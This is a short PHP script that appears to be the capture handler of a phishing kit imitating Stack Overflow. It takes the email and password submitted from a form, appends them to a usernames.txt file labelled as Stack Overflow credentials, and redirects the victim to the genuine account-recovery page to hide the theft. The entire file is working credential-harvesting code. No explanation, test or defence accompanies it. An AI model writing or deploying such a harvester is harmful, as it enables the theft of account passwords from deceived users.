<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Stackoverflow Username: " . $_POST['email'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://stackoverflow.com/users/account-recovery');
exit();
?>